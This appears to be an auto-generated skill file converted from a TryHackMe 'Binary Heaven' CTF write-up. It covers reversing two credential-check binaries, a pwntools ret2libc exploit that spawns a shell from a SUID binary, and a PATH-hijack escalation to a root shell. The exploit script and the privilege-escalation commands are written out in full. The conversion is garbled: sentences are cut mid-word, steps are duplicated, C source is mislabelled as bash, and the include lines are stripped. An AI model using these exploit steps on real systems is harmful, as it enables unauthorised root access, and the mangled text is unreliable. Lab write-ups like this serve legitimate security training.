---
id: challenge-binary-heaven-fae763
name: Binary Heaven
description: These two binaries, A and B, contained the ssh username and password respectively. They were in C and Go, i.e. angel_A was 17kb and angel_B was ~2mb :D
category: pwn
triggers: [binary heaven, ret2libc, tryhackme, binary, heaven]
tools: [python, pwntools, gdb, strings, file, cyberchef]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: chrispritchard-ctf-writeups-c728b7c2ca15
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [ghidra]
---
# Binary Heaven

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `chrispritchard-ctf-writeups-c728b7c2ca15.json` (`TECH-47C214BEA7D9C885`)
**Source validation:** `imported`

## When to use

- Binary Heaven
- ret2libc
- TryHackMe

## Steps

### 1. C Binary 'angel_A'

Opening this in ghidra showed code similar to the following: Following that username pointer back showed a block of bytes a bit like this: If you look closely, you can see every fourth byte looks a bit like its in the ascii range, which kind of matches with this code from the check: username + (long)local_c * 4, e.g. take the index we are up to, multiply it by four, and check against that byte. Furthermore, there was a ^ 4 permutation too. I took the bytes from the above block, put them in cyber

```bash
printf("\x1b[36m\nSay my username >> \x1b[0m");
  fgets((char *)local_15,9,stdin);
  local_c = 0;
  while( true ) {
    if (7 < local_c) {
      puts("\x1b[32m\nCorrect! That is my name!\x1b[0m");
      return 0;
    }
    if (*(int *)(username + (long)local_c * 4) != (char)(local_15[local_c] ^ 4) + 8) break;
    local_c = local_c + 1;
  }
```

**Expected:** showed a block of bytes a bit like this: If you look closely, you can see every fourth byte looks a bit like its in the ascii range, which kind of matches with this code from the check: username + (long)local_c * 4, e.

### 2. C Binary 'angel_A' (command 2)

Opening this in ghidra showed code similar to the following: Following that username pointer back showed a block of bytes a bit like this: If you look closely, you can see every fourth byte looks a bit like its in the ascii range, which kind of matches with this code from the check: username + (long)local_c * 4, e.g. take the index we are up to, multiply it by four, and check against that byte. Furthermore, there was a ^ 4 permutation too. I took the bytes from the above block, put them in cyber Documented artifact: 00104060 6b undefined16Bh [0] XREF[3]: Entry Point(*), main:00101202(*), main:00101209(R) 00104061 00 undefined100h [1] 00104062 00 undefined100h [2] 00104063 00 undefined100h [3] 00104064 79 undefined179h [4] 00104065 00 undefined100h [5] 00104066 00 undefined100h [6] 00104067 00 undefined100h [7] 00104068 6d undefined16Dh [8] 00104069 00 undefined100h [9] 0010406a 00

**Expected:** showed a block of bytes a bit like this: If you look closely, you can see every fourth byte looks a bit like its in the ascii range, which kind of matches with this code from the check: username + (long)local_c * 4, e.

### 3. Go Binary 'angel_B'

This challenge was a lot harder. Being Go, opening it in ghidra showed a huge mess, and even though I found where the input is checked, it used some sort of memory check rather than string compare to do it. Furthermore, in a go binary, strings are not stored just as null terminated byte sets: instead they're all in one huge blog which, since a given go binary includes a lot of its standard library, has a huge mass of other strings in there too. I tried a few things, including straight brute forc

```bash
if ((puVar2 == (undefined *)0xb) &&
     (puVar14 = puVar2,
     runtime.memequal(CONCAT71(uVar8,uVar7),CONCAT71(uVar6,uVar5),(int)extraout_RDX,0xb,uVar9,uVar11
                      ,*puVar13,&DAT_004cad0b,0xb,cVar15), uVar4 = extraout_RDX_01, cVar15 != '\0'))
  {
```

**Expected:** showed a huge mess, and even though I found where the input is checked, it used some sort of memory check rather than string compare to do it.

### 4. Part 2: Pwning 'pwn_me'

On the box was the user flag, and a suid binary running as the user binexgod, called pwn_me. When run, this would tell you the system location then wait for input. The system location changed each time - ASLR (address space layout randomisation) was enabled on the box. This stumped me for a bit - as I said, I am not experienced at binex. I worked out the buffer size was roughly 28 characters and tried, like a blind caveman, shoving the system address into the overwrite position without luck. I w

```python
from pwn import *

p = process('./pwn_me')

p.recvline()
line2 = p.recvline()
system = int(line2.split(b': ')[1].split(b'\n')[0], 16)
binsh = system + 0x14733c

payload  = b'A' * 32
payload += p32(system)
payload += p32(0x0)
payload += p32(binsh)

p.clean()
p.sendline(payload)
p.interactive()
```

**Expected:** return-oriented-programming/ret2libc.

### 5. Part 3: Privesc to Root

The final privesc was a bit of a throwaway: there was another suid binary called vuln, which had the source file besides it: There was a script which printed an animated nyancat in the terminal (by this point I had added my public key to binexgod's ssh folder so I could just ssh in, getting a nice terminal) but I am pretty sure that was just there as a red herring. The above looked like a plain path exploit, and it was: And I had a root shell and the final flag :)

```bash
#include 
#include 
#include 
#include 
#include 

int main(int argc, char **argv, char **envp)
{
  gid_t gid;
  uid_t uid;
  gid = getegid();
  uid = geteuid();

  setresgid(gid, gid, gid);
  setresuid(uid, uid, uid);

  system("/usr/bin/env echo Get out of heaven lol");
}
```

### 6. Part 3: Privesc to Root (command 2)

The final privesc was a bit of a throwaway: there was another suid binary called vuln, which had the source file besides it: There was a script which printed an animated nyancat in the terminal (by this point I had added my public key to binexgod's ssh folder so I could just ssh in, getting a nice terminal) but I am pretty sure that was just there as a red herring. The above looked like a plain path exploit, and it was: And I had a root shell and the final flag :)

```bash
echo /bin/sh -p > echo
chmod +x ./echo
export PATH=/home/binexgod:$PATH
./vuln
```

## Placeholders to review

`CONCAT71`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
